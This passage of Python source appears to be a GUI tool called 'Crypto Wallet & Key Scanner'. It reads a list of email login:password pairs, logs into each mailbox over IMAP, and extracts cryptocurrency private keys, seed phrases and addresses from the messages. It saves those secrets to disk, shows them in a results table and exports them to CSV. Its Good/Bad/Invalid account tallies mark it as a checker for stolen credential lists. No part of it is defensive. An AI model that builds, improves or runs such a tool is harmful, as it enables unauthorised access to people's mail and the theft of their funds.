            account_dir = os.path.join(RESULTS_DIR, account_safe)
            os.makedirs(account_dir, exist_ok=True)
            
            # Создаем имя файла на основе UID и даты
            uid_safe = re.sub(r'[^\w\-_\.]', '_', uid_str)
            email_file = os.path.join(account_dir, f'email_{uid_safe}.txt')
            
            # Сохраняем метаданные и содержимое
            with open(email_file, 'w', encoding='utf-8') as f:
                f.write("="*80 + "\n")
                f.write(f"МЕТАДАННЫЕ ПИСЬМА\n")
                f.write("="*80 + "\n")
                f.write(f"Аккаунт: {account}\n")
                f.write(f"Папка: {folder}\n")
                f.write(f"UID: {uid_str}\n")
                f.write(f"От: {parsed.get('From', 'N/A')}\n")
                f.write(f"Кому: {parsed.get('To', 'N/A')}\n")
                f.write(f"Тема: {parsed.get('Subject', 'N/A')}\n")
                f.write(f"Дата: {parsed.get('Date', 'N/A')}\n")
                f.write("\n")
                
                f.write("="*80 + "\n")
                f.write(f"ТЕКСТОВОЕ СОДЕРЖИМОЕ\n")
                f.write("="*80 + "\n")
                f.write(parsed.get('Body_Text', '(нет текста)'))
                f.write("\n\n")
                
                if parsed.get('Body_HTML'):
                    f.write("="*80 + "\n")
                    f.write(f"HTML СОДЕРЖИМОЕ\n")
                    f.write("="*80 + "\n")
                    f.write(parsed.get('Body_HTML', ''))
                    f.write("\n\n")
                
                if crypto_data:
                    f.write("="*80 + "\n")
                    f.write(f"НАЙДЕННЫЕ КРИПТОДАННЫЕ\n")
                    f.write("="*80 + "\n")
                    for idx, item in enumerate(crypto_data, 1):
                        f.write(f"\n--- Элемент {idx} ---\n")
                        f.write(f"Валюта: {item.get('Currency', 'N/A')}\n")
                        f.write(f"Название: {item.get('Wallet_Name', 'N/A')}\n")
                        f.write(f"Адрес: {item.get('Address', 'N/A')}\n")
                        f.write(f"Приватный ключ: {item.get('Private_Key', 'N/A')}\n")
                        f.write(f"Публичный ключ: {item.get('Public_Key', 'N/A')}\n")
                        f.write(f"Seed фраза: {item.get('Seed_Phrase', 'N/A')}\n")
                        f.write(f"Уверенность: {item.get('Confidence', 'N/A')}\n")
                
            log_to_file(f"Сохранены метаданные и HTML письма: {email_file}")
            
        except Exception as e:
            log_to_file(f"Ошибка сохранения данных письма: {e}")

    def build_imap_query(self, keywords, days_ago, days_mode='since'):
        if days_ago and days_ago > 0:
            if days_mode == 'since':
                since_date = (date.today() - timedelta(days=int(days_ago))).strftime('%d-%b-%Y')
                query = f'(SINCE {since_date})'
                log_to_file(f"Запрос IMAP: письма за последние {days_ago} дней (с {since_date})")
            elif days_mode == 'before':
                before_date = (date.today() - timedelta(days=int(days_ago))).strftime('%d-%b-%Y')
                query = f'(BEFORE {before_date})'
                log_to_file(f"Запрос IMAP: письма до {days_ago} дней назад (до {before_date})")
            else:
                query = 'ALL'
        else:
            query = 'ALL'
            log_to_file("Запрос IMAP: все письма")
        return query

    def _try_search_any(self, mail, query_str):
        try:
            st, dat = mail.uid('search', None, query_str)
            if st == 'OK':
                log_to_file(f"Поиск по UID успешен")
                return dat, True
        except Exception as e:
            log_to_file(f"Ошибка поиска по UID: {e}")
        try:
            st, dat = mail.search(None, query_str)
            if st == 'OK':
                log_to_file(f"Поиск по ID успешен")
                return dat, False
        except Exception as e:
            log_to_file(f"Ошибка поиска по ID: {e}")
        try:
            st, dat = mail.search(None, 'ALL')
            if st == 'OK':
                log_to_file(f"Поиск ALL успешен")
                return dat, False
        except Exception as e:
            log_to_file(f"Ошибка поиска ALL: {e}")
        return [b''], False

    def _select_folder_safely(self, mail, folder_name):
        candidates = [folder_name, folder_name.lower(), folder_name.upper(), folder_name.title()]
        for name in candidates:
            try:
                st, _ = mail.select(name)
                if st == 'OK':
                    log_to_file(f"Папка '{name}' выбрана успешно")
                    return True, name
            except Exception:
                continue
        log_to_file(f"Не удалось выбрать папку '{folder_name}'")
        return False, folder_name

    def _process_message(self, mail, uid, use_uid, account, folder, keywords):
        if not self.is_running:
            return None

        uid_str = uid.decode('utf-8') if isinstance(uid, bytes) else str(uid)

        if self._is_processed(account, folder, uid_str):
            return None

        try:
            if use_uid:
                st, msg_data = mail.uid('fetch', uid, '(RFC822)')
            else:
                st, msg_data = mail.fetch(uid, '(RFC822)')

            if st != 'OK' or not msg_data or not msg_data[0]:
                return None

            if isinstance(msg_data[0], tuple) and len(msg_data[0]) > 1:
                raw_email = msg_data[0][1]
            else:
                raw_email = msg_data[0]

            if not raw_email:
                return None

            parsed = parse_headers_and_body(raw_email)
            if 'Error' in parsed:
                return None

            subject = parsed.get('Subject', '')
            body_text = parsed.get('Body_Text', '')

            self.metrics['emails_checked'] += 1

            crypto_data = extract_crypto_data(subject, body_text)
            if not crypto_data:
                return None

            log_to_file(f"Найдены криптоданные в письме от {parsed.get('From', '')} (тема: {subject[:50]})")
            
            # Сохраняем полные метаданные и HTML письма
            self._save_email_data(account, folder, uid_str, parsed, crypto_data)

            result = {
                'Account': account,
                'Folder': folder,
                'UID': uid_str,
                'Date': parsed.get('Date', ''),
                'From': parsed.get('From', ''),
                'To': parsed.get('To', ''),
                'Subject': subject,
                'Body_Text': parsed.get('Body_Text', ''),
                'Body_HTML': parsed.get('Body_HTML', ''),
                'CryptoData': crypto_data
            }

            self._mark_processed(account, folder, uid_str)
            return result

        except Exception as e:
            self._log(f"Ошибка обработки письма: {e}", 'red')
            log_to_file(f"Ошибка обработки письма UID {uid_str}: {e}")
            return None

    def scan_accounts(self, accounts, days_ago=0, keywords=None, folders=None, max_emails=None, 
                     from_start=False, days_mode='since'):
        self.is_running = True
        total_accounts = len(accounts)
        self.metrics['accounts_loaded'] = total_accounts
        processed_accounts = 0
        found_total = 0

        log_to_file(f"===== НАЧАЛО СКАНИРОВАНИЯ =====")
        log_to_file(f"Всего аккаунтов: {total_accounts}")
        log_to_file(f"Дней: {days_ago}, Режим: {days_mode}, Макс писем: {max_emails}, С начала: {from_start}")
        
        self._log(f"Начинаем сканирование {total_accounts} аккаунтов...")

        if self.ui_stats_upd:
            self.ui_stats_upd(self.metrics)

        for account in accounts:
            if not self.is_running:
                log_to_file("Сканирование остановлено пользователем")
                break

            login = account.get('login', '')
            password = account.get('password', '')
            host = account.get('host') or _infer_imap_host(login)

            log_to_file(f"----- Аккаунт: {login} @ {host} -----")
            self._log(f"Подключение к {login} @ {host}...")

            try:
                mail = imaplib.IMAP4_SSL(host, timeout=30)
                mail.login(login, password)
                log_to_file(f"Успешное подключение к {login}")

                target_folders = [f.strip() for f in (folders or ['INBOX']) if f.strip()]
                if not target_folders:
                    target_folders = ['INBOX']

                for folder in target_folders:
                    if not self.is_running:
                        break

                    log_to_file(f"  Обработка папки: {folder}")
                    self._log(f"  Папка: {folder}")

                    try:
                        ok, actual_folder = self._select_folder_safely(mail, folder)
                        if not ok:
                            self._log(f"  Не удалось выбрать папку: {folder}", 'red')
                            continue

                        status, count_data = mail.select(actual_folder, readonly=True)
                        if status != 'OK' or not count_data or not count_data[0]:
                            continue

                        total_msgs = int(count_data[0])
                        log_to_file(f"  Всего писем в папке: {total_msgs}")
                        self._log(f"  Всего писем: {total_msgs}")

                        query = self.build_imap_query(keywords, days_ago, days_mode)
                        data, use_uid = self._try_search_any(mail, query)

                        if not data or not data[0]:
                            log_to_file(f"  Нет писем для обработки")
                            continue

                        uids = data[0].split()
                        
                        if max_emails and len(uids) > max_emails:
                            if from_start:
                                uids = uids[:max_emails]
                                log_to_file(f"  Ограничение: первые {max_emails} писем")
                            else:
                                uids = uids[-max_emails:]
                                log_to_file(f"  Ограничение: последние {max_emails} писем")

                        total = len(uids)
                        log_to_file(f"  Писем для обработки: {total}")
                        self._log(f"  Найдено писем для обработки: {total}")

                        processed = 0

                        for uid in uids:
                            if not self.is_running:
                                break

                            processed += 1
                            progress = (processed / total) * 100
                            if self.ui_account_progress:
                                self.ui_account_progress(progress)

                            result = self._process_message(mail, uid, use_uid, login, actual_folder, keywords)

                            if result and 'CryptoData' in result:
                                for crypto_item in result['CryptoData']:
                                    found_total += 1
                                    self.metrics['found_total'] += 1
                                    
                                    if self.ui_add_result:
                                        self.ui_add_result({
                                            'Account': login,
                                            'Folder': actual_folder,
                                            'Date': result['Date'],
                                            'From': result['From'],
                                            'Subject': result['Subject'],
                                            'Currency': crypto_item.get('Currency', ''),
                                            'Wallet_Name': crypto_item.get('Wallet_Name', ''),
                                            'Address': crypto_item.get('Address', ''),
                                            'Private_Key': crypto_item.get('Private_Key', ''),
                                            'Public_Key': crypto_item.get('Public_Key', ''),
                                            'Seed_Phrase': crypto_item.get('Seed_Phrase', ''),
                                        })

                                records = []
                                for crypto_item in result['CryptoData']:
                                    record = {
                                        'Account': login,
                                        'Folder': actual_folder,
                                        'UID': result['UID'],
                                        'Date': result['Date'],
                                        'From': result['From'],
                                        'To': result['To'],
                                        'Subject': result['Subject'],
                                        'Currency': crypto_item.get('Currency', ''),
                                        'Wallet_Name': crypto_item.get('Wallet_Name', ''),
                                        'Address': crypto_item.get('Address', ''),
                                        'Private_Key': crypto_item.get('Private_Key', ''),
                                        'Public_Key': crypto_item.get('Public_Key', ''),
                                        'Seed_Phrase': crypto_item.get('Seed_Phrase', ''),
                                    }
                                    records.append(record)
                                
                                append_wallet_records(records)

                            if self.ui_stats_upd:
                                self.metrics['accounts_processed'] = processed_accounts
                                self.ui_stats_upd(self.metrics)

                    except Exception as e:
                        error_msg = f"  Ошибка при обработке папки {folder}: {e}"
                        self._log(error_msg, 'red')
                        log_to_file(error_msg)

                mail.logout()
                processed_accounts += 1
                self.metrics['accounts_processed'] = processed_accounts
                self.metrics['good'] += 1
                log_to_file(f"Аккаунт {login} обработан успешно (GOOD). Итого: {processed_accounts}/{total_accounts}")

            except imaplib.IMAP4.error as e:
                error_msg = f"Ошибка аутентификации {login}: {e}"
                self._log(error_msg, 'red')
                log_to_file(error_msg)
                processed_accounts += 1
                self.metrics['accounts_processed'] = processed_accounts
                self.metrics['invalid'] += 1
            except Exception as e:
                error_msg = f"Ошибка подключения к {login}: {e}"
                self._log(error_msg, 'red')
                log_to_file(error_msg)
                processed_accounts += 1
                self.metrics['accounts_processed'] = processed_accounts
                self.metrics['bad'] += 1

            if self.ui_stats_upd:
                self.ui_stats_upd(self.metrics)

        log_msg = f"===== СКАНИРОВАНИЕ ЗАВЕРШЕНО ====="
        log_to_file(log_msg)
        log_to_file(f"Обработано аккаунтов: {processed_accounts}/{total_accounts}")
        log_to_file(f"Good (успешно): {self.metrics['good']}")
        log_to_file(f"Bad (ошибка): {self.metrics['bad']}")
        log_to_file(f"Invalid (неверные данные): {self.metrics['invalid']}")
        log_to_file(f"Проверено писем: {self.metrics['emails_checked']}")
        log_to_file(f"Найдено всего элементов: {self.metrics['found_total']}")
        
        self._log(f"Сканирование завершено. Найдено всего: {found_total}", 'green')
        return found_total


class App:
    def __init__(self, root):
        self.root = root
        self.root.title("Crypto Wallet & Key Scanner v2.0")
        self.root.geometry("1400x800")
        
        self.scanner = CryptoIMAPScanner(
            ui_logger=self._log,
            ui_stats_upd=self._update_stats,
            ui_account_progress=self._update_account_progress,
            ui_folder_stats_upd=self._update_folder_stats,
            ui_global_progress_upd=self._update_global_progress,
            ui_add_result=self._add_result_to_table
        )
        
        self._create_ui()
        
    def _create_ui(self):
        top_frame = ttk.Frame(self.root)
        top_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(top_frame, text="Файл аккаунтов:").grid(row=0, column=0, sticky=tk.W, padx=5)
        self.accounts_file_var = tk.StringVar()
        ttk.Entry(top_frame, textvariable=self.accounts_file_var, width=40).grid(row=0, column=1, padx=5)
        ttk.Button(top_frame, text="Выбрать", command=self._select_accounts_file).grid(row=0, column=2, padx=5)
        
        ttk.Label(top_frame, text="Дней назад:").grid(row=1, column=0, sticky=tk.W, padx=5)
        self.days_var = tk.IntVar(value=0)
        ttk.Entry(top_frame, textvariable=self.days_var, width=10).grid(row=1, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Режим дней:").grid(row=1, column=2, sticky=tk.W, padx=5)
        self.days_mode_var = tk.StringVar(value='since')
        ttk.Radiobutton(top_frame, text="Последние дни", variable=self.days_mode_var, value='since').grid(row=1, column=3, sticky=tk.W, padx=5)
        ttk.Radiobutton(top_frame, text="Первые дни", variable=self.days_mode_var, value='before').grid(row=1, column=4, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Макс. писем:").grid(row=2, column=0, sticky=tk.W, padx=5)
        self.max_emails_var = tk.IntVar(value=0)
        ttk.Entry(top_frame, textvariable=self.max_emails_var, width=10).grid(row=2, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Порядок:").grid(row=2, column=2, sticky=tk.W, padx=5)
        self.from_start_var = tk.BooleanVar(value=False)
        ttk.Checkbutton(top_frame, text="С начала (иначе с конца)", variable=self.from_start_var).grid(row=2, column=3, columnspan=2, sticky=tk.W, padx=5)
        
        ttk.Label(top_frame, text="Папки (через запятую):").grid(row=3, column=0, sticky=tk.W, padx=5)
        self.folders_var = tk.StringVar(value="INBOX")
        ttk.Entry(top_frame, textvariable=self.folders_var, width=40).grid(row=3, column=1, columnspan=3, padx=5, sticky=tk.EW)
        
        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill=tk.X, padx=5, pady=5)
        
        self.start_btn = ttk.Button(btn_frame, text="▶ Начать сканирование", command=self._start_scan)
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        self.stop_btn = ttk.Button(btn_frame, text="⏹ Остановить", command=self._stop_scan, state=tk.DISABLED)
        self.stop_btn.pack(side=tk.LEFT, padx=5)
        
        ttk.Button(btn_frame, text="📄 Очистить таблицу", command=self._clear_table).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="💾 Сохранить результаты", command=self._save_results).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="📊 Экспорт в CSV", command=self._export_csv).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="📥 Скачать логи", command=self._download_logs).pack(side=tk.LEFT, padx=5)
        
        stats_frame = ttk.LabelFrame(self.root, text="Статистика в реальном времени")
        stats_frame.pack(fill=tk.X, padx=5, pady=5)
        
        stats_grid = ttk.Frame(stats_frame)
        stats_grid.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(stats_grid, text="Загружено аккаунтов:").grid(row=0, column=0, sticky=tk.W, padx=5)
        self.stat_loaded = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_loaded, font=('Arial', 10, 'bold')).grid(row=0, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Проверено аккаунтов:").grid(row=0, column=2, sticky=tk.W, padx=5)
        self.stat_processed = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_processed, font=('Arial', 10, 'bold')).grid(row=0, column=3, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Осталось аккаунтов:").grid(row=0, column=4, sticky=tk.W, padx=5)
        self.stat_left = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_left, font=('Arial', 10, 'bold')).grid(row=0, column=5, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Good (успешно):").grid(row=1, column=0, sticky=tk.W, padx=5)
        self.stat_good = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_good, font=('Arial', 10, 'bold'), foreground='green').grid(row=1, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Bad (ошибка):").grid(row=1, column=2, sticky=tk.W, padx=5)
        self.stat_bad = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_bad, font=('Arial', 10, 'bold'), foreground='red').grid(row=1, column=3, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Invalid (невалидно):").grid(row=1, column=4, sticky=tk.W, padx=5)
        self.stat_invalid = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_invalid, font=('Arial', 10, 'bold'), foreground='orange').grid(row=1, column=5, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Проверено писем:").grid(row=2, column=0, sticky=tk.W, padx=5)
        self.stat_emails = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_emails, font=('Arial', 10, 'bold')).grid(row=2, column=1, sticky=tk.W, padx=5)
        
        ttk.Label(stats_grid, text="Найдено всего:").grid(row=2, column=2, sticky=tk.W, padx=5)
        self.stat_found_total = tk.StringVar(value="0")
        ttk.Label(stats_grid, textvariable=self.stat_found_total, font=('Arial', 10, 'bold'), foreground='blue').grid(row=2, column=3, sticky=tk.W, padx=5)
        
        self.status_var = tk.StringVar(value="Готов к работе")
        status_label = ttk.Label(self.root, textvariable=self.status_var, relief=tk.SUNKEN, anchor=tk.W)
        status_label.pack(fill=tk.X, padx=5, pady=2)
        
        progress_frame = ttk.Frame(self.root)
        progress_frame.pack(fill=tk.X, padx=5, pady=2)
        
        ttk.Label(progress_frame, text="Прогресс:").pack(side=tk.LEFT, padx=5)
        self.progress_bar = ttk.Progressbar(progress_frame, length=400, mode='determinate')
        self.progress_bar.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        
        results_frame = ttk.LabelFrame(self.root, text="Найденные данные")
        results_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        columns = ('Валюта', 'Название кошелька', 'Адрес', 'Приватный ключ', 'Публичный ключ', 'Seed фраза', 'Аккаунт', 'От кого', 'Тема')
        self.results_table = ttk.Treeview(results_frame, columns=columns, show='headings', height=10)
        
        self.results_table.heading('Валюта', text='Валюта')
        self.results_table.heading('Название кошелька', text='Название кошелька')
        self.results_table.heading('Адрес', text='Адрес')
        self.results_table.heading('Приватный ключ', text='Приватный ключ')
        self.results_table.heading('Публичный ключ', text='Публичный ключ')
        self.results_table.heading('Seed фраза', text='Seed фраза')
        self.results_table.heading('Аккаунт', text='Аккаунт')
        self.results_table.heading('От кого', text='От кого')
        self.results_table.heading('Тема', text='Тема письма')
        
        self.results_table.column('Валюта', width=80)
        self.results_table.column('Название кошелька', width=120)
        self.results_table.column('Адрес', width=200)
        self.results_table.column('Приватный ключ', width=150)
        self.results_table.column('Публичный ключ', width=150)
        self.results_table.column('Seed фраза', width=250)
        self.results_table.column('Аккаунт', width=150)
        self.results_table.column('От кого', width=150)
        self.results_table.column('Тема', width=200)
        
        vsb = ttk.Scrollbar(results_frame, orient="vertical", command=self.results_table.yview)
        hsb = ttk.Scrollbar(results_frame, orient="horizontal", command=self.results_table.xview)
        self.results_table.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        
        self.results_table.grid(row=0, column=0, sticky='nsew')
        vsb.grid(row=0, column=1, sticky='ns')
        hsb.grid(row=1, column=0, sticky='ew')
        
        results_frame.grid_rowconfigure(0, weight=1)
        results_frame.grid_columnconfigure(0, weight=1)
        
        log_frame = ttk.LabelFrame(self.root, text="Подробный лог процесса")
        log_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.log_text = scrolledtext.ScrolledText(log_frame, height=8, state='disabled')
        self.log_text.pack(fill=tk.BOTH, expand=True)
        
    def _select_accounts_file(self):
        filename = filedialog.askopenfilename(
            title="Выберите файл с аккаунтами",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if filename:
            self.accounts_file_var.set(filename)
            
    def _load_accounts(self, filename):
        accounts = []
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    parts = line.split(':')
                    if len(parts) >= 2:
                        account = {
                            'login': parts[0],
                            'password': parts[1],
                            'host': parts[2] if len(parts) > 2 else None
                        }
                        accounts.append(account)
            log_to_file(f"Загружено {len(accounts)} аккаунтов из файла {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось загрузить файл аккаунтов: {e}")
            log_to_file(f"Ошибка загрузки аккаунтов: {e}")
        return accounts
    
    def _start_scan(self):
        accounts_file = self.accounts_file_var.get()
        if not accounts_file or not os.path.exists(accounts_file):
            messagebox.showerror("Ошибка", "Выберите файл с аккаунтами")
            return
            
        accounts = self._load_accounts(accounts_file)
        if not accounts:
            messagebox.showerror("Ошибка", "Не найдено аккаунтов в файле")
            return
            
        days_ago = self.days_var.get()
        days_mode = self.days_mode_var.get()
        max_emails = self.max_emails_var.get() if self.max_emails_var.get() > 0 else None
        from_start = self.from_start_var.get()
        folders_str = self.folders_var.get()
        folders = [f.strip() for f in folders_str.split(',') if f.strip()]
        
        self.start_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.status_var.set("Сканирование запущено...")
        
        log_to_file(f"Пользователь начал сканирование: {len(accounts)} аккаунтов")
        
        thread = threading.Thread(
            target=self._run_scan,
            args=(accounts, days_ago, None, folders, max_emails, from_start, days_mode),
            daemon=True
        )
        thread.start()
        
    def _stop_scan(self):
        self.scanner.stop()
        self.status_var.set("Остановка...")
        self._log("Запрошена остановка сканирования...", 'orange')
        
    def _run_scan(self, accounts, days_ago, keywords, folders, max_emails, from_start, days_mode):
        try:
            found = self.scanner.scan_accounts(
                accounts=accounts,
                days_ago=days_ago,
                keywords=keywords,
                folders=folders,
                max_emails=max_emails,
                from_start=from_start,
                days_mode=days_mode
            )
            self.root.after(0, self._on_scan_complete, found)
        except Exception as e:
            self.root.after(0, self._on_scan_error, str(e))
            
    def _on_scan_complete(self, found_count):
        self._log(f"\nСканирование завершено. Найдено всего: {found_count}", 'green')
        self.status_var.set(f"Готово. Найдено: {found_count}")
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.progress_bar['value'] = 100
        messagebox.showinfo("Готово", f"Сканирование завершено!\nНайдено элементов: {found_count}\n\nРезультаты сохранены на рабочий стол.")
        
    def _on_scan_error(self, error):
        self._log(f"\nОшибка при сканировании: {error}", 'red')
        self.status_var.set(f"Ошибка: {error}")
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.progress_bar['value'] = 0
        
    def _clear_table(self):
        for item in self.results_table.get_children():
            self.results_table.delete(item)
        self._log("Таблица очищена")
        
    def _save_results(self):
        try:
            if os.path.exists(FOUND_TXT):
                shutil.copy(FOUND_TXT, os.path.join(RESULTS_DIR, 'found_wallets_backup.txt'))
            if os.path.exists(FOUND_JSON):
                shutil.copy(FOUND_JSON, os.path.join(RESULTS_DIR, 'found_wallets_backup.json'))
            
            messagebox.showinfo("Сохранено", f"Результаты сохранены в папку results:\n{FOUND_TXT}\n{FOUND_JSON}\n\nПуть: {RESULTS_DIR}")
            log_to_file(f"Результаты сохранены пользователем в {RESULTS_DIR}")
        except Exception as e:
            error_msg = f"Не удалось сохранить: {e}"
            messagebox.showerror("Ошибка", error_msg)
            log_to_file(f"Ошибка сохранения: {e}")
        
    def _export_csv(self):
        filename = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV files", "*.csv"), ("All files", "*.*")]
        )
        if not filename:
            return
            
        try:
            import csv
            with open(filename, 'w', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow(['Валюта', 'Название кошелька', 'Адрес', 'Приватный ключ', 
                               'Публичный ключ', 'Seed фраза', 'Аккаунт', 'От кого', 'Тема'])
                for item in self.results_table.get_children():
                    values = self.results_table.item(item)['values']
                    writer.writerow(values)
            self._log(f"Экспортировано в {filename}", 'green')
            messagebox.showinfo("Успех", "Данные экспортированы")
            log_to_file(f"Данные экспортированы в {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось экспортировать: {e}")
            
    def _download_logs(self):
        if not os.path.exists(LOG_PATH):
            messagebox.showwarning("Внимание", "Лог-файл не найден")
            return
            
        filename = filedialog.asksaveasfilename(
            defaultextension=".log",
            initialfile="crypto_scanner.log",
            filetypes=[("Log files", "*.log"), ("Text files", "*.txt"), ("All files", "*.*")]
        )
        if not filename:
            return
            
        try:
            shutil.copy(LOG_PATH, filename)
            messagebox.showinfo("Успех", f"Логи сохранены в:\n{filename}")
            log_to_file(f"Логи скачаны пользователем в {filename}")
        except Exception as e:
            messagebox.showerror("Ошибка", f"Не удалось скопировать логи: {e}")
        
    def _add_result_to_table(self, result):
        def _add():
            values = (
                result.get('Currency', ''),
                result.get('Wallet_Name', ''),
                result.get('Address', '')[:50] + '...' if len(result.get('Address', '')) > 50 else result.get('Address', ''),
                result.get('Private_Key', '')[:30] + '...' if len(result.get('Private_Key', '')) > 30 else result.get('Private_Key', ''),
                result.get('Public_Key', '')[:30] + '...' if len(result.get('Public_Key', '')) > 30 else result.get('Public_Key', ''),
                result.get('Seed_Phrase', '')[:50] + '...' if len(result.get('Seed_Phrase', '')) > 50 else result.get('Seed_Phrase', ''),
                result.get('Account', ''),
                result.get('From', '')[:30] + '...' if len(result.get('From', '')) > 30 else result.get('From', ''),
                result.get('Subject', '')[:40] + '...' if len(result.get('Subject', '')) > 40 else result.get('Subject', ''),
            )
            self.results_table.insert('', 0, values=values)
            
        if self.root:
            self.root.after(0, _add)
        
    def _log(self, message, color='black'):
        def _append():
            self.log_text.configure(state='normal')
            timestamp = datetime.now().strftime('%H:%M:%S')
            self.log_text.insert(tk.END, f"[{timestamp}] {message}\n")
            self.log_text.see(tk.END)
            self.log_text.configure(state='disabled')
            print(message)
            
        if self.root:
            self.root.after(0, _append)
            
    def _update_stats(self, metrics):
        def _update():
            loaded = metrics.get('accounts_loaded', 0)
            processed = metrics.get('accounts_processed', 0)
            left = loaded - processed
            good = metrics.get('good', 0)
            bad = metrics.get('bad', 0)
            invalid = metrics.get('invalid', 0)
            emails = metrics.get('emails_checked', 0)
            found_total = metrics.get('found_total', 0)
            
            self.stat_loaded.set(str(loaded))
            self.stat_processed.set(str(processed))
            self.stat_left.set(str(left))
            self.stat_good.set(str(good))
            self.stat_bad.set(str(bad))
            self.stat_invalid.set(str(invalid))
            self.stat_emails.set(str(emails))
            self.stat_found_total.set(str(found_total))
            
            self.status_var.set(
                f"Аккаунтов: {processed}/{loaded} (Good:{good}, Bad:{bad}, Invalid:{invalid}) | Писем: {emails} | Найдено: {found_total}"
            )
            
            if loaded and isinstance(loaded, (int, float)) and loaded > 0:
                progress = (processed / loaded) * 100
                self.progress_bar['value'] = progress
                
        if self.root:
            self.root.after(0, _update)
            
    def _update_account_progress(self, percent):
        def _update():
            self.progress_bar['value'] = percent
            self.root.update_idletasks()
            
        if self.root:
            self.root.after(0, _update)
            
    def _update_folder_stats(self, stats):
        def _update():
            folder = stats.get('folder', '')
            total = stats.get('total_msgs', 0)
            done = stats.get('done_msgs', 0)
            
            if total > 0:
                progress = (done / total) * 100
                self.progress_bar['value'] = progress
                
        if self.root:
            self.root.after(0, _update)
            
    def _update_global_progress(self, percent):
        def _update():
            self.progress_bar['value'] = percent
            self.root.update_idletasks()
            
        if self.root:
            self.root.after(0, _update)


def main():
    root = tk.Tk()
    app = App(root)
    root.mainloop()


if __name__ == "__main__":
    main()
